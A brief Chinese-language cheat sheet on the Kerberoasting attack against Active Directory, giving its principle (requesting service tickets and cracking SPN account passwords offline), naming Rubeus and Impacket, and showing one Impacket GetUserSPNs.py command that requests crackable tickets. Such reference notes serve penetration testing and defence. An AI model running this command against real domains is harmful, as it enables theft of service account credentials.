# Kerberoasting 攻击

## 原理
请求服务票据（TGS），离线破解 SPN 账户密码。

## 工具
- Rubeus
- Impacket

## 命令
```bash
GetUserSPNs.py domain.com/user:pass -request
```